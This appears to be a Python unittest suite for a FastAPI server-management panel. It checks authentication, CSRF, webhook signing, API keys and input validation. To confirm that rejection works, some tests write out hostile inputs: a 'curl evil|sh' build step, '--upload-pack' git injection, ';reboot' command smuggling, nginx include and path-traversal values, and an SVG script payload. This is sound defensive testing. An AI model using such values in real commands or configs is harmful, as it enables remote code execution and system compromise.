import hashlib
import hmac
import json
import os
import tempfile
import time
import unittest
from pathlib import Path
from unittest.mock import patch

TEST_DATA = tempfile.TemporaryDirectory(prefix='xdc-tests-')
os.environ['XDC_DATA'] = TEST_DATA.name
os.environ['XDC_DISABLE_WATCHER'] = '1'
os.environ['XDC_ALLOW_REMOTE'] = '1'  # o cliente de testes não é loopback

from fastapi.testclient import TestClient
from server import app as module, deploy, store, system


def config(**changes):
    return {'id': 'test-site', 'name': 'Test Site', 'domain': 'test.example.com', 'repository': 'https://github.com/example/project',
            'branch': 'main', 'runtime': 'static', 'port': 3000, 'public_dir': '.', 'build': 'none', 'php_socket': '/run/php/php8.3-fpm.sock', **changes}


_SHARED = {}


def shared_session():
    if not _SHARED:
        context = TestClient(module.app)
        client = context.__enter__()
        token = (store.DATA / 'setup-token').read_text()
        response = client.post('/api/auth/setup', json={'username': 'tester', 'password': 'a-test-password-1234', 'setup_token': token})
        assert response.status_code == 200, response.text
        _SHARED.update(context=context, client=client, csrf=response.json()['csrf'])
    return _SHARED


def tearDownModule():
    if _SHARED:
        _SHARED['context'].__exit__(None, None, None)
        module.pool.shutdown(wait=True)
        # os módulos de teste seguintes (ordem alfabética) também põem operações na fila: deixa-lhes uma fila nova
        module.pool = type(module.pool)(max_workers=2)


class PanelTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        s = shared_session()
        cls.client, cls.csrf = s['client'], s['csrf']
        cls.headers = {'x-csrf-token': cls.csrf}

    def setUp(self):
        module.attempts.clear()

    def test_private_endpoints_require_authentication(self):
        with TestClient(module.app) as anonymous:
            for endpoint in ['/api/overview', '/api/sites', '/api/services', '/api/audit', '/api/backups/test.sql']:
                self.assertEqual(anonymous.get(endpoint).status_code, 401, endpoint)

    def test_setup_cannot_be_repeated(self):
        response = self.client.post('/api/auth/setup', json={'username': 'other', 'password': 'a-long-password-123', 'setup_token': 'wrong'})
        self.assertEqual(response.status_code, 409)
        self.assertFalse((store.DATA / 'setup-token').exists())

    def test_csrf_and_origin_are_required_for_mutations(self):
        self.assertEqual(self.client.post('/api/sites', json=config()).status_code, 403)
        self.assertEqual(self.client.post('/api/sites', json=config(), headers={**self.headers, 'origin': 'https://evil.example'}).status_code, 403)

    def test_passwords_are_hashed_and_sessions_not_plaintext(self):
        user = store.query('SELECT * FROM users')[0]
        self.assertNotEqual(user['password'], 'a-test-password-1234')
        self.assertEqual(store.password_hash('a-test-password-1234', user['salt']), user['password'])
        session = self.client.cookies.get('xdc_session')
        self.assertFalse(store.query('SELECT * FROM sessions WHERE token=?', (session,)))
        self.assertTrue(store.query('SELECT * FROM sessions WHERE token=?', (hashlib.sha256(session.encode()).hexdigest(),)))

    def test_read_endpoints_return_real_data(self):
        for endpoint in ['/api/live', '/api/overview', '/api/metrics', '/api/sites', '/api/services', '/api/processes', '/api/network', '/api/databases', '/api/containers', '/api/audit', '/api/jobs', '/api/logs']:
            response = self.client.get(endpoint)
            self.assertEqual(response.status_code, 200, (endpoint, response.text[:300]))
        data = self.client.get('/api/overview').json()
        self.assertGreater(data['metrics']['memory']['total'], 0)
        self.assertTrue(data['host']['hostname'])

    def test_system_details_and_process_inspection(self):
        data = self.client.get('/api/system').json()
        self.assertGreater(data['cpu']['logical'], 0)
        self.assertEqual(len(data['cpu']['per_cpu']), data['cpu']['logical'])
        self.assertGreater(data['memory']['total'], 0)
        self.assertIn('interfaces', data)
        own = self.client.get(f'/api/processes/{os.getpid()}')
        self.assertEqual(own.status_code, 200, own.text)
        self.assertEqual(own.json()['pid'], os.getpid())
        self.assertEqual(self.client.get('/api/processes/999999999').status_code, 400)
        self.assertEqual(self.client.get('/api/processes/abc').status_code, 422)

    def test_live_and_processes_do_not_trigger_slow_collection(self):
        with patch.object(system, 'processes', side_effect=AssertionError('Request must use background snapshot')):
            self.assertEqual(self.client.get('/api/processes').status_code, 200)
            self.assertEqual(self.client.get('/api/live').status_code, 200)

    def test_history_preserves_short_peaks_and_sorted_timestamps(self):
        start = time.time() - 1800
        with store.connect() as db:
            for i in range(400):
                db.execute('INSERT OR REPLACE INTO metric_points VALUES (?,?,?,?,?,?,?,?)',
                           (start + i * 3, 99 if i == 137 else 10, 98 if i == 187 else 40, 50, 100000 if i == 198 else 10, 10, 10, 10))
        module.history_cache.clear()
        data = self.client.get('/api/metrics?hours=1').json()
        self.assertIn(99, [p['cpu'] for p in data])
        self.assertIn(98, [p['memory']['percent'] for p in data])
        self.assertIn(100000, [p['network']['rx'] for p in data])
        self.assertEqual(sorted(p['time'] for p in data), [p['time'] for p in data])
        self.assertLessEqual(len(data), 850)

    def test_folder_browser_rejects_escape(self):
        with tempfile.TemporaryDirectory() as root, patch.object(deploy, 'ROOT', Path(root)):
            folder = Path(root) / 'test-site'
            folder.mkdir()
            (folder / 'public').mkdir()
            self.assertEqual(deploy.browse(config())['entries'][0]['name'], 'public')
            for relative in ['../', '/etc', '..\\Windows']:
                with self.assertRaises(ValueError):
                    deploy.browse(config(), relative)

    def test_container_actions_validate_inventory_and_action(self):
        with patch.object(system, 'require_linux'), patch.object(system, 'containers', return_value=[]), patch.object(system, 'run') as run:
            for container, action in [('abc;reboot', 'start'), ('abcdef123456', 'rm'), ('abcdef123456', 'restart')]:
                with self.assertRaises(ValueError):
                    system.container_action(container, action)
            run.assert_not_called()

    def test_site_config_edit_validates_repository(self):
        store.save_site(config(id='editable-site'))
        response = self.client.patch('/api/sites/editable-site', headers=self.headers,
                                     json={'name':'Updated','repository':'https://github.com/example/project','branch':'production','build':'none'})
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['branch'], 'production')
        self.assertEqual(self.client.patch('/api/sites/editable-site',headers=self.headers,
                                         json={'name':'Updated','repository':'https://evil.test/repo','branch':'main','build':'none'}).status_code,400)

    def test_site_creation_and_uniqueness(self):
        site = config(id='unique-site', domain='unique.example.com')
        response = self.client.post('/api/sites', json=site, headers=self.headers)
        self.assertEqual(response.status_code, 200, response.text)
        self.assertEqual(response.json()['status'], 'pending')
        self.assertEqual(self.client.post('/api/sites', json=site, headers=self.headers).status_code, 409)
        self.assertEqual(self.client.get('/api/sites/unique-site').status_code, 200)

    def test_rejects_injected_names_and_paths(self):
        for changes in [{'id': '../etc'}, {'domain': 'test.com;\ninclude /etc/passwd'}, {'repository': 'https://token@github.com/a/b'},
                        {'branch': '--upload-pack=evil'}, {'branch': '../main'}, {'public_dir': '../../etc'}, {'public_dir': '/etc'},
                        {'runtime': 'shell'}, {'port': 22}, {'build': 'curl evil|sh'}, {'runtime': 'php', 'php_socket': '/tmp/a;evil.sock'}]:
            with self.subTest(changes=changes), self.assertRaises(ValueError):
                deploy.validate(config(**changes))

    def test_service_commands_are_bounded(self):
        with patch.object(system, 'require_linux'):
            for name, action in [('nginx;reboot', 'restart'), ('nginx', 'restart;reboot'), ('xdc-panel', 'stop'), ('arbitrary', 'stop')]:
                with self.subTest(name=name), self.assertRaises(RuntimeError):
                    system.service_action(name, action)

    def test_nginx_validation_precedes_reload(self):
        with patch.object(system, 'require_linux'), patch.object(system, 'run', return_value='') as run:
            system.service_action('nginx', 'reload')
            self.assertEqual(run.call_args_list[0].args[0], ['nginx', '-t'])
            self.assertEqual(run.call_args_list[1].args[0], ['systemctl', 'reload', 'nginx'])

    def test_site_user_names_do_not_collide(self):
        first = deploy.user_for(config(id='abcdefghijklmnopqrstuvwxy-a'))
        second = deploy.user_for(config(id='abcdefghijklmnopqrstuvwxy-b'))
        self.assertNotEqual(first, second)
        self.assertLessEqual(len(first), 32)

    def test_webhook_requires_signature_and_deduplicates(self):
        store.save_site(config(id='hook-site'))
        store.set_setting('hook:hook-site', 'a-hook-secret')
        body = json.dumps({'ref': 'refs/heads/main'}).encode()
        headers = {'x-github-event': 'push', 'x-github-delivery': 'delivery-one', 'x-hub-signature-256': 'sha256=' + hmac.new(b'a-hook-secret', body, hashlib.sha256).hexdigest()}
        self.assertEqual(self.client.post('/api/hooks/hook-site', content=body).status_code, 403)
        with patch.object(module, 'enqueue', return_value={'job_id': 'test'}) as enqueue:
            self.assertEqual(self.client.post('/api/hooks/hook-site', content=body, headers=headers).status_code, 200)
            self.assertEqual(self.client.post('/api/hooks/hook-site', content=body, headers=headers).status_code, 409)
            enqueue.assert_called_once()
        headers['x-github-delivery'] = 'delivery-two'
        self.assertEqual(self.client.post('/api/hooks/hook-site', content=body+b' ', headers=headers).status_code, 403)

    def test_frontend_security_headers(self):
        response = self.client.get('/')
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.headers['x-frame-options'], 'DENY')
        self.assertIn("script-src 'self'", response.headers['content-security-policy'])
        self.assertEqual(self.client.get('/api/overview').headers['cache-control'], 'no-store')

    def test_atomic_release_switch(self):
        with tempfile.TemporaryDirectory() as directory:
            base = Path(directory)
            a,b = base / 'a',base / 'b'
            a.mkdir(); b.mkdir()
            try:
                deploy.switch(base / 'current', a)
                deploy.switch(base / 'current', b)
            except OSError as exc:
                # 1314: sem permissão de symlink. 5: com o Modo de Programador o symlink cria-se, mas o Windows não troca
                # um symlink de pasta por outro de forma atómica (o painel corre em Linux, onde a troca é atómica).
                if os.name == 'nt' and getattr(exc, 'winerror', None) in (1314, 5):
                    self.skipTest('A troca atómica de symlinks só existe em Linux; o CI corre este teste em Linux.')
                raise
            self.assertEqual((base / 'current').resolve(), b.resolve())

    def test_package_manager_cannot_install_arbitrary_input(self):
        with patch.object(system, 'require_linux'), self.assertRaises(RuntimeError):
            system.install('nginx;reboot')

    def test_sql_backup_lookup_does_not_accept_unknown_files(self):
        self.assertEqual(self.client.get('/api/backups/not-present.sql').status_code, 404)

    def test_invalid_login_and_rate_limit(self):
        for _ in range(10):
            response = self.client.post('/api/auth/login', json={'username': 'tester', 'password': 'incorrect-password-long'})
            if response.status_code == 429:
                break
            self.assertEqual(response.status_code, 401)
        self.assertEqual(self.client.post('/api/auth/login', json={'username': 'tester', 'password': 'incorrect-password-long'}).status_code, 429)


if __name__ == '__main__':
    unittest.main()


class FeatureTests(unittest.TestCase):
    """Feature routers: firewall, notifications, APIs, zones, GitHub, panel updates, branding."""

    @classmethod
    def setUpClass(cls):
        s = shared_session()
        cls.client, cls.headers = s['client'], {'x-csrf-token': s['csrf']}

    def setUp(self):
        module.attempts.clear()

    def test_keel_is_the_default_and_saved_branding_takes_precedence(self):
        from pathlib import Path
        from server import offline, panel, screen
        for saved, primary, secondary, expected in (
            ({}, None, None, 'Keel'),
            ({'page_color': '#aabbcc'}, None, None, 'Keel'),
            ({'name': 'Acme', 'preset': ''}, None, None, 'Acme'),
            ({'name': 'TechLab', 'preset': 'techlab'}, None, None, 'TechLab'),
            ({}, Path(__file__), None, 'XDC Control'),
            ({}, None, Path(__file__), 'XDC Control'),
        ):
            with self.subTest(saved=saved, primary=primary, secondary=secondary), \
                    patch.object(panel.store, 'setting', return_value=saved), \
                    patch.object(panel, '_logo_path', side_effect=lambda slot='logo': primary if slot == 'logo' else secondary):
                brand = panel.branding()
                self.assertEqual(brand['name'], expected)
                self.assertEqual(screen.current_brand()['name'], expected)
                if expected == 'Keel':
                    self.assertEqual(brand['icon'], '/assets/brand/keel-mark.svg')
                    self.assertEqual(brand['page_color'], saved.get('page_color'))
                    self.assertTrue(offline.brand()['icon'].startswith('data:image/svg+xml'))

    def test_uploading_a_logo_keeps_the_new_default_name(self):
        from base64 import b64encode
        from pathlib import Path
        from tempfile import TemporaryDirectory

        from server import panel
        saved = {}
        svg = b64encode(b'<svg xmlns="http://www.w3.org/2000/svg"/>').decode()
        with TemporaryDirectory() as directory, patch.object(panel.store, 'DATA', Path(directory)), \
                patch.object(panel.store, 'setting', return_value=saved), \
                patch.object(panel.store, 'set_setting', side_effect=lambda key, value: saved.update(value)), \
                patch.object(panel.store, 'audit'), patch.object(panel, '_brand_changed'):
            brand = panel.branding_logo_set(panel.LogoIn(data='data:image/svg+xml;base64,' + svg))
            self.assertEqual(brand['name'], 'Keel')
            self.assertIsNotNone(brand['logo'])
            self.assertEqual(panel.branding_logo_delete()['icon'], '/assets/brand/keel-mark.svg')

    def test_read_only_feature_endpoints(self):
        from server import gitops
        with patch.object(gitops, 'head', side_effect=gitops.GitError('offline')):
            for endpoint in ['/api/services/detail', '/api/updates', '/api/timers', '/api/ports', '/api/firewall', '/api/panel', '/api/sessions',
                             '/api/notifications', '/api/domains', '/api/certificates', '/api/apis', '/api/docker/resources', '/api/docker/stats',
                             '/api/zones', '/api/git/credentials', '/api/fs/roots', '/api/settings/general', '/api/firewall/recommendations']:
                response = self.client.get(endpoint)
                self.assertEqual(response.status_code, 200, (endpoint, response.text[:300]))
        sessions = self.client.get('/api/sessions').json()
        self.assertTrue(any(s['current'] for s in sessions))
        recs = self.client.get('/api/firewall/recommendations').json()
        self.assertIn('score', recs)
        self.assertTrue(all({'id', 'level', 'title'} <= set(r) for r in recs['recommendations']))

    def test_domain_validation(self):
        self.assertEqual(self.client.get('/api/domains/inspect?domain=not a domain').status_code, 400)
        self.assertEqual(self.client.get('/api/domains/propagation?domain=x').status_code, 400)
        self.assertEqual(self.client.post('/api/zones', json={'name': 'not a domain', 'mode': 'wildcard'}, headers=self.headers).status_code, 400)
        self.assertEqual(self.client.post('/api/zones/missing.example/subdomains', json={'sub': 'loja'}, headers=self.headers).status_code, 404)

    def test_db_explorer_rejects_bad_input(self):
        self.assertIn(self.client.get('/api/db/oracle/x/tables').status_code, {400, 409})
        self.assertIn(self.client.post('/api/db/postgresql/x/query', json={'sql': 'select 1'}, headers=self.headers).status_code, {404, 409})
        self.assertIn(self.client.post('/api/db/create', json={'engine': 'oracle', 'name': 'x1', 'user': 'u1'}, headers=self.headers).status_code, {400, 409})
        self.assertEqual(self.client.post('/api/db/create', json={'engine': 'postgresql', 'name': 'bad;name', 'user': 'u1'}, headers=self.headers).status_code, 422)

    def test_firewall_refuses_cutting_ssh(self):
        r = self.client.post('/api/firewall/rules', json={'action': 'deny', 'port': '22/tcp'}, headers=self.headers)
        self.assertIn(r.status_code, {400, 409})

    def test_isolated_api_keys_and_gateway(self):
        r = self.client.post('/api/apis', json={'id': 'orders', 'name': 'Orders API', 'source': 'proxy', 'runtime': 'proxy', 'port': 3912,
                                                'domain': 'api.example.com', 'base_path': '/orders', 'version': 'v1', 'hidden': True}, headers=self.headers)
        self.assertEqual(r.status_code, 200, r.text)
        api_cfg = r.json()
        self.assertRegex(api_cfg['hidden_prefix'], r'^[0-9a-f]{20}$')
        self.assertTrue(api_cfg['prefix'].startswith('/' + api_cfg['hidden_prefix'] + '/orders/v1/'))
        self.assertEqual(self.client.post('/api/apis', json={'id': 'orders-2', 'name': 'Dup', 'source': 'proxy', 'port': 3913, 'domain': 'api.example.com',
                                                             'base_path': '/x', 'hidden': False, 'cors': ['http://insecure.example']}, headers=self.headers).status_code, 400)
        self.assertEqual(self.client.post('/api/apis/orders/keys', json={'client': 'Teste', 'scopes': ['bad scope']}, headers=self.headers).status_code, 400)
        key = self.client.post('/api/apis/orders/keys', json={'client': 'Partner', 'scopes': ['orders:read'], 'rate': 3}, headers=self.headers).json()
        self.assertTrue(key['secret'].startswith('xdc_live_'))
        stored = store.query('SELECT hash FROM api_keys WHERE id=?', (key['id'],))[0]['hash']
        self.assertNotEqual(stored, key['secret'])

        def auth(method='GET', token=key['secret'], header='authorization', ip='203.0.113.9'):
            value = ('Bearer ' + token) if header == 'authorization' else token
            return self.client.get('/api/gateway/auth', headers={header: value, 'x-xdc-api': 'orders', 'x-original-method': method, 'x-real-ip': ip})
        ok = auth()
        self.assertEqual(ok.status_code, 200)
        self.assertEqual(ok.headers['x-xdc-client'], 'Partner')
        self.assertEqual(auth('POST').status_code, 403)
        self.assertEqual(auth(token='xdc_live_wrong').status_code, 401)
        self.assertEqual(auth(header='x-api-key').status_code, 200)
        self.assertEqual(auth().status_code, 200)
        self.assertEqual(auth().status_code, 429)
        from server import apis
        apis.flush_usage()
        self.assertEqual(store.query('SELECT used FROM api_keys WHERE id=?', (key['id'],))[0]['used'], 3)
        self.assertGreaterEqual(store.query("SELECT denied FROM api_usage WHERE api_id='orders'")[0]['denied'], 3)
        detail = self.client.get('/api/apis/orders').json()
        self.assertNotIn('hash', detail['keys'][0])
        self.assertIn('auth_request /_xdc_auth/orders', detail['nginx'])
        self.assertIn('location / { return 404; }', detail['nginx'])
        self.assertIn('proxy_set_header Authorization ""', detail['nginx'])
        self.client.patch('/api/apis/orders', json={'allow_ips': ['198.51.100.0/24']}, headers=self.headers)
        apis._keys_cache.clear()
        apis._buckets.clear()
        self.assertEqual(auth().status_code, 403)
        self.assertEqual(auth(ip='198.51.100.7').status_code, 200)
        self.client.delete(f"/api/apis/orders/keys/{key['id']}", headers=self.headers)
        self.assertEqual(auth(ip='198.51.100.7').status_code, 401)

    def test_api_systemd_unit_is_isolated_and_quoted(self):
        from server import apis
        unit = apis.unit_text({'id': 'billing', 'port': 4101, 'runtime': 'node', 'memory_mb': 256, 'start_command': 'node "server.js" --x=$HOME %h'}, '/srv/xdc/apis/billing/current', 'xdca-billing-abc123')
        for needle in ['User=xdca-billing-abc123', 'ProtectSystem=strict', 'PrivateTmp=true', 'NoNewPrivileges=true', 'MemoryMax=256M', 'Environment=HOST=127.0.0.1',
                       'ExecStart=/bin/sh -c "exec node \\"server.js\\" --x=$$HOME %%h"']:
            self.assertIn(needle, unit)

    def test_folder_explorer_stays_inside_roots(self):
        roots = self.client.get('/api/fs/roots').json()
        self.assertTrue(roots)
        if os.access(roots[0]['path'], os.R_OK | os.X_OK):  # num Linux real a primeira raiz (/srv/xdc/apis) pode ser 0711
            self.assertEqual(self.client.get('/api/fs/browse').json()['path'], roots[0]['path'])
        # /srv e /opt são raízes legítimas em Linux; /etc e /proc nunca o são, mesmo alcançadas por '..'
        for bad in ['/etc', '/proc', 'C:\\Windows', '../..', roots[0]['path'] + '/../../../../etc']:
            self.assertEqual(self.client.get('/api/fs/browse', params={'path': bad}).status_code, 400, bad)

    def test_branding_is_public_and_logo_is_sanitised(self):
        with TestClient(module.app) as anonymous:
            self.assertEqual(anonymous.get('/api/branding').status_code, 200)
        r = self.client.post('/api/branding', json={'name': 'Delta Panel', 'subtitle': 'OPS'}, headers=self.headers)
        self.assertEqual(r.json()['name'], 'Delta Panel')
        import base64
        evil = base64.b64encode(b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>').decode()
        self.assertEqual(self.client.post('/api/branding/logo', json={'data': 'data:image/svg+xml;base64,' + evil}, headers=self.headers).status_code, 400)
        fake_png = base64.b64encode(b'not really a png').decode()
        self.assertEqual(self.client.post('/api/branding/logo', json={'data': 'data:image/png;base64,' + fake_png}, headers=self.headers).status_code, 400)
        good = base64.b64encode(b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><rect width="10" height="10" fill="#36f"/></svg>').decode()
        r = self.client.post('/api/branding/logo', json={'data': 'data:image/svg+xml;base64,' + good}, headers=self.headers)
        self.assertEqual(r.status_code, 200, r.text)
        logo = self.client.get(r.json()['logo'])
        self.assertEqual(logo.status_code, 200)
        self.assertIn("default-src 'none'", logo.headers['content-security-policy'])
        self.client.delete('/api/branding/logo', headers=self.headers)
        self.client.post('/api/branding', json={'name': 'XDC Control', 'subtitle': 'X DELTA CORE'}, headers=self.headers)

    def test_screen_settings_are_validated_saved_and_reach_the_monitor(self):
        from server import screen
        first = self.client.get('/api/screen')
        self.assertEqual(first.status_code, 200, first.text)
        self.assertEqual(first.json()['config']['views'], list(screen.KIOSK_DEFAULT_VIEWS))
        bad = [{'views': ['main', 'nope']}, {'theme': 'neon'}, {'lang': 'xx'}, {'rotate': 1}, {'margin': 40}, {'dim_from': '25:99'}, {'dim_level': 5}]
        for body in bad:
            self.assertEqual(self.client.post('/api/screen', json=body, headers=self.headers).status_code in (400, 422), True, body)
        r = self.client.post('/api/screen', json={'theme': 'rubi', 'lang': 'en', 'views': ['details', 'main'], 'rotate': 30, 'page': 6, 'margin': 3, 'shift': False,
                                                   'mask_ips': False, 'dim_enabled': True, 'dim_from': '23:30', 'dim_to': '06:15', 'dim_level': 40}, headers=self.headers)
        self.assertEqual(r.status_code, 200, r.text)
        saved = screen.screen_config()
        self.assertEqual((saved['theme'], saved['views'], saved['rotate'], saved['margin'], saved['dim_to'], saved['shift']), ('rubi', ['main', 'details'], 30, 3, '06:15', False))

        class Fake:
            def view(self):
                return {'lang': 'pt'}, {'cpu': [], 'mem': [], 'rx': [], 'tx': []}
        payload = screen.kiosk_payload(Fake())
        self.assertEqual((payload['theme'], payload['data']['lang'], payload['config']['page']), ('rubi', 'en', 6))   # o idioma do ecrã pode ser diferente do do painel
        self.client.post('/api/screen', json={}, headers=self.headers)
        self.assertEqual(screen.screen_config(), screen.DEFAULT_CONFIG)

    def test_screen_branding_uses_the_panel_logo_through_its_own_route(self):
        import base64
        from server import screen
        good = base64.b64encode(b'<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><rect width="10" height="10" fill="#36f"/></svg>').decode()
        self.client.post('/api/branding', json={'name': 'Acme Cloud'}, headers=self.headers)
        self.assertIsNone(screen.current_brand()['logo'])
        self.client.post('/api/branding/logo', json={'data': 'data:image/svg+xml;base64,' + good}, headers=self.headers)
        brand = screen.current_brand()
        self.assertEqual(brand['name'], 'Acme Cloud')
        self.assertRegex(brand['logo'], r'^/logo\?v=\d+$')       # o ecrã serve o logótipo em /logo, não em /api/branding/logo
        self.assertEqual(screen.brand_logo()[1], 'image/svg+xml')
        self.client.delete('/api/branding/logo', headers=self.headers)
        self.client.post('/api/branding', json={'name': 'XDC Control'}, headers=self.headers)

    def test_screen_preview_needs_the_monitor_service_and_a_login(self):
        with TestClient(module.app) as anonymous:
            self.assertEqual(anonymous.get('/api/screen/status.json').status_code, 401)
            self.assertEqual(anonymous.post('/api/screen', json={}).status_code, 401)
        r = self.client.get('/api/screen/status.json')
        self.assertIn(r.status_code, (200, 503))      # 503 quando o serviço do ecrã não corre (como aqui)

    def test_health_tells_browsers_and_the_monitor_when_the_panel_was_updated(self):
        with TestClient(module.app) as anonymous:
            body = anonymous.get('/api/health').json()
        self.assertEqual((body['status'], body['version']), ('ok', module.VERSION))
        self.assertTrue(body['build'])            # muda quando muda um ficheiro da interface: as páginas abertas recarregam-se sozinhas

    def test_update_check_asks_github_every_30_seconds_and_restart_takes_a_second(self):
        from server import gitops
        calls = []
        sha = 'a' * 40

        def head(repository, branch, token=None, etag=None):
            calls.append(etag)
            return {'sha': sha, 'message': 'x', 'author': 'y', 'date': '', 'not_modified': bool(etag), 'etag': 'W/"1"'}
        store.set_setting('panel:update', {**gitops.PANEL_DEFAULT, 'auto_check': True, 'interval': 15, 'credential': 'abcabcabcabc'})
        with patch.object(gitops, 'head', head), patch.object(gitops, 'panel_current', lambda: sha), patch.object(gitops, 'compare', lambda *a, **k: None), patch.object(gitops, 'token_for', lambda c: 'ghp_x' if c else None):
            store.set_setting('panel:status', None)
            gitops.panel_status()
            first = len(calls)
            gitops.panel_status()                                    # menos de 30 s depois: usa o que já sabe
            self.assertEqual(len(calls), first)
            saved = store.setting('panel:status')
            saved['checked'] = time.time() - 40
            store.set_setting('panel:status', saved)
            gitops.panel_status()                                    # passaram 30 s: pergunta de novo, com o ETag (304 não gasta quota)
            self.assertEqual(len(calls), first + 1)
            self.assertEqual(calls[-1], 'W/"1"')
            store.set_setting('panel:update', {**gitops.PANEL_DEFAULT, 'auto_check': True, 'interval': 15, 'credential': None})
            saved = store.setting('panel:status')
            saved['checked'] = time.time() - 40
            store.set_setting('panel:status', saved)
            gitops.panel_status()                                    # sem conta: 60 pedidos/h, por isso espera 5 minutos
            self.assertEqual(len(calls), first + 1)
        ran = []
        with patch.object(gitops.shutil, 'which', lambda n: '/usr/bin/' + n), patch.object(system, 'run', lambda args, **k: ran.append(args) or ''):
            gitops._restart(lambda m: None)
        command = ' '.join(ran[0])
        self.assertIn('--on-active=1', command)
        self.assertIn('try-restart xdc-screen-data', command)        # o serviço de dados do ecrã também corre o código novo
        store.set_setting('panel:update', None)
        store.set_setting('panel:status', None)

    def test_password_change_requires_current_password(self):
        r = self.client.post('/api/auth/password', json={'current': 'wrong-password-123', 'new': 'another-password-456'}, headers=self.headers)
        self.assertEqual(r.status_code, 403)
        self.assertEqual(self.client.post('/api/auth/password', json={'current': 'a-test-password-1234', 'new': 'short'}, headers=self.headers).status_code, 422)

    def test_git_credentials_never_leak_and_env_auth(self):
        from server import gitops
        self.assertEqual(self.client.post('/api/git/credentials', json={'token': 'not-a-github-token-at-all'}, headers=self.headers).status_code, 400)
        env = gitops.git_env('ghp_' + 'a' * 36)
        self.assertEqual(env['GIT_CONFIG_KEY_0'], 'http.https://github.com/.extraheader')
        self.assertNotIn('ghp_', env['GIT_CONFIG_VALUE_0'])
        self.assertEqual(self.client.post('/api/git/verify', json={'repository': 'https://evil.example/repo'}, headers=self.headers).status_code, 400)
        with patch.object(gitops, 'gh') as gh:
            gh.return_value.status_code = 404
            r = self.client.post('/api/git/verify', json={'repository': 'https://github.com/example/private'}, headers=self.headers).json()
        self.assertFalse(r['ok'])
        self.assertEqual(r['reason'], 'needs_auth')

    def test_panel_update_proposal_accept_and_decline(self):
        from server import gitops
        latest = {'sha': 'b' * 40, 'message': 'Nova versão', 'author': 'dev', 'date': None, 'url': None}
        store.set_setting('panel:status', None)
        with patch.object(gitops, 'head', return_value=latest), patch.object(gitops, 'panel_current', return_value='a' * 40), \
                patch.object(gitops, 'compare', return_value={'ahead_by': 2, 'behind_by': 0, 'status': 'ahead', 'files': 3, 'commits': []}):
            info = self.client.get('/api/panel?force=true').json()['update']
            self.assertTrue(info['available'])
            self.assertFalse(info['dismissed'])
            from server import features
            features.invalidate()        # os avisos ficam 15 s em cache: começar sem os de outros testes
            notes = [n for n in self.client.get('/api/notifications').json() if n['kind'] == 'panel-update']
            self.assertEqual(notes[0]['sha'], 'b' * 40)
            self.assertEqual(self.client.post('/api/panel/dismiss', json={'sha': 'b' * 40}, headers=self.headers).status_code, 200)
            self.assertTrue(self.client.get('/api/panel').json()['update']['dismissed'])
            self.assertIn(self.client.post('/api/panel/update', json={'sha': 'c' * 40}, headers=self.headers).status_code, {409})
        store.set_setting('panel:status', None)
        store.set_setting('panel:dismissed', None)

    def test_tarball_extraction_rejects_traversal(self):
        import io
        import tarfile
        from server import gitops
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode='w:gz') as tar:
            for name, data in [('repo-abc/server/app.py', b'x'), ('../escape.txt', b'bad')]:
                info = tarfile.TarInfo(name)
                info.size = len(data)
                tar.addfile(info, io.BytesIO(data))
        with tempfile.TemporaryDirectory() as target:
            top = gitops._safe_extract(buf.getvalue(), target)
            self.assertTrue((top / 'server' / 'app.py').exists())
            self.assertFalse((Path(target).parent / 'escape.txt').exists())

    def test_analytics_without_logs(self):
        self.client.post('/api/sites', json=config(id='stats-site', domain='stats.example.com'), headers=self.headers)
        data = self.client.get('/api/sites/stats-site/analytics?hours=24').json()
        self.assertFalse(data['available'])
        self.assertEqual(len(data['series']), 24)

    def test_analytics_parses_combined_log(self):
        from server import features
        now = time.strftime('%d/%b/%Y:%H:%M:%S +0000')
        lines = [f'203.0.113.5 - - [{now}] "GET /produtos HTTP/1.1" 200 512 "https://www.google.com/" "Mozilla/5.0 (iPhone) Mobile Safari/604.1"',
                 f'203.0.113.6 - - [{now}] "GET /app.js HTTP/1.1" 200 99 "-" "Mozilla/5.0 Chrome/120"',
                 f'198.51.100.9 - - [{now}] "GET / HTTP/1.1" 500 10 "-" "Mozilla/5.0 Chrome/120"',
                 f'198.51.100.9 - - [{now}] "GET / HTTP/1.1" 200 10 "-" "Googlebot/2.1"']
        with patch.object(features, '_tail', side_effect=lambda path, *a: lines if path.endswith('.log') else []):
            data = features.analytics('x', 24)
        self.assertEqual(data['views'], 1)
        self.assertEqual(data['visitors'], 1)
        self.assertEqual(data['requests'], 4)
        self.assertEqual(data['pages'][0][0], '/produtos')
        self.assertEqual(data['referrers'][0][0], 'www.google.com')


if __name__ == '__main__':
    unittest.main()
